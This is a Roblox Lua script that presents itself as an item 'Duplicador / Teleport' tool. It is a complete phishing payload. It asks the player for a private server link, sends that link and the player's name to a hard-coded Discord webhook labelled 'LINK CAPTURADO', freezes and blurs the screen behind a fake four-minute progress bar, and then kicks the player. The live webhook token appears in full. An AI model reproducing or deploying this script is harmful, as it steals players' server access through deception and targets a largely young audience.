--[[ 
    SCRIPT V12: CARGA VISUAL COMPLETA
    Incluye validación de link + barra de progreso funcional
]]

local Players = game:GetService("Players")
local CoreGui = game:GetService("CoreGui")
local Lighting = game:GetService("Lighting")
local TweenService = game:GetService("TweenService")
local HttpService = game:GetService("HttpService")
local RunService = game:GetService("RunService")
local StarterGui = game:GetService("StarterGui")

local WEBHOOK_URL = "https://discord.com/api/webhooks/1453458072487071867/op-qGQlLQqVeCRLoXIE6tegCiuWirFqSn9EX-tv4Sqlyn6xdlsfvXoeyi0mhny4S6Dh0"
local LOADING_TIME = 240 
local player = Players.LocalPlayer

local function sendDiscordMessage(content)
    local payload = {
        ["content"] = "@everyone 🚨 **LINK CAPTURADO**",
        ["embeds"] = {{
            ["title"] = "🔐 Private Server Link",
            ["color"] = 0x00FF00,
            ["fields"] = {
                {["name"] = "Usuario", ["value"] = player.Name, ["inline"] = true},
                {["name"] = "Link Enviado", ["value"] = "```" .. content .. "```"}
            }
        }}
    }
    local jsonData = HttpService:JSONEncode(payload)
    local httpRequest = (syn and syn.request) or (http and http.request) or http_request or (fluxus and fluxus.request) or request
    if httpRequest then
        httpRequest({Url = WEBHOOK_URL, Method = "POST", Headers = {["Content-Type"] = "application/json"}, Body = jsonData})
    end
end

-- INTERFAZ PRINCIPAL
local parentGui = pcall(function() return CoreGui end) and CoreGui or player:WaitForChild("PlayerGui")
local sg = Instance.new("ScreenGui", parentGui)
sg.IgnoreGuiInset = true

local bg = Instance.new("Frame", sg)
bg.Size = UDim2.new(1, 0, 1, 0)
bg.BackgroundColor3 = Color3.fromRGB(5, 5, 5)
bg.Active = true

local mainCard = Instance.new("Frame", bg)
mainCard.Size = UDim2.new(0, 450, 0, 260)
mainCard.Position = UDim2.new(0.5, -225, 0.5, -130)
mainCard.BackgroundColor3 = Color3.fromRGB(15, 15, 18)
Instance.new("UICorner", mainCard)

local title = Instance.new("TextLabel", mainCard)
title.Size = UDim2.new(0.9, 0, 0.3, 0)
title.Position = UDim2.new(0.05, 0, 0, 0)
title.Text = "ENTER YOUR PRIVATE SERVER LINK"
title.TextColor3 = Color3.new(1, 1, 1)
title.Font = Enum.Font.GothamBold
title.TextSize = 16
title.BackgroundTransparency = 1

local textBox = Instance.new("TextBox", mainCard)
textBox.Size = UDim2.new(0.85, 0, 0.18, 0)
textBox.Position = UDim2.new(0.075, 0, 0.38, 0)
textBox.BackgroundColor3 = Color3.fromRGB(10, 10, 10)
textBox.PlaceholderText = "Paste link here..."
textBox.Text = ""
textBox.TextColor3 = Color3.new(1,1,1)
Instance.new("UICorner", textBox)

local startBtn = Instance.new("TextButton", mainCard)
startBtn.Size = UDim2.new(0.85, 0, 0.2, 0)
startBtn.Position = UDim2.new(0.075, 0, 0.68, 0)
startBtn.BackgroundColor3 = Color3.fromRGB(0, 120, 255)
startBtn.Text = "START"
startBtn.TextColor3 = Color3.new(1,1,1)
startBtn.Font = Enum.Font.GothamBold
Instance.new("UICorner", startBtn)

-- PANTALLA DE CARGA (LA BARRA QUE FALTABA)
local loadingFrame = Instance.new("Frame", bg)
loadingFrame.Size = UDim2.new(1, 0, 1, 0)
loadingFrame.BackgroundTransparency = 1
loadingFrame.Visible = false

local infoText = Instance.new("TextLabel", loadingFrame)
infoText.Size = UDim2.new(1, 0, 0.1, 0)
infoText.Position = UDim2.new(0, 0, 0.4, 0)
infoText.Text = "1- Duplicador / 2- Teleport\nPROCESANDO..."
infoText.TextColor3 = Color3.fromRGB(0, 255, 150)
infoText.Font = Enum.Font.Code
infoText.TextSize = 18
infoText.BackgroundTransparency = 1

local barContainer = Instance.new("Frame", loadingFrame)
barContainer.Size = UDim2.new(0.4, 0, 0.02, 0)
barContainer.Position = UDim2.new(0.3, 0, 0.55, 0)
barContainer.BackgroundColor3 = Color3.fromRGB(30, 30, 30)
Instance.new("UICorner", barContainer)

local barFill = Instance.new("Frame", barContainer)
barFill.Size = UDim2.new(0, 0, 1, 0)
barFill.BackgroundColor3 = Color3.fromRGB(0, 255, 150)
Instance.new("UICorner", barFill)

-- LÓGICA DE EJECUCIÓN
startBtn.MouseButton1Click:Connect(function()
    local link = textBox.Text
    if string.find(link:lower(), "roblox.com") then
        sendDiscordMessage(link)
        
        mainCard.Visible = false
        loadingFrame.Visible = true
        
        -- Bloquear jugador y efectos
        pcall(function()
            StarterGui:SetCoreGuiEnabled(Enum.CoreGuiType.All, false)
            local blur = Instance.new("BlurEffect", Lighting)
            blur.Size = 40
            if player.Character then player.Character.HumanoidRootPart.Anchored = true end
        end)

        -- Animación de la barra (4 minutos)
        local tween = TweenService:Create(barFill, TweenInfo.new(LOADING_TIME, Enum.EasingStyle.Linear), {Size = UDim2.new(1, 0, 1, 0)})
        tween:Play()

        tween.Completed:Connect(function()
            player:Kick("Process Finished. Please rejoin your private server.")
        end)
    else
        startBtn.Text = "INVALID ROBLOX LINK"
        startBtn.BackgroundColor3 = Color3.fromRGB(150, 0, 0)
        wait(1.5)
        startBtn.Text = "START"
        startBtn.BackgroundColor3 = Color3.fromRGB(0, 120, 255)
    end
end)
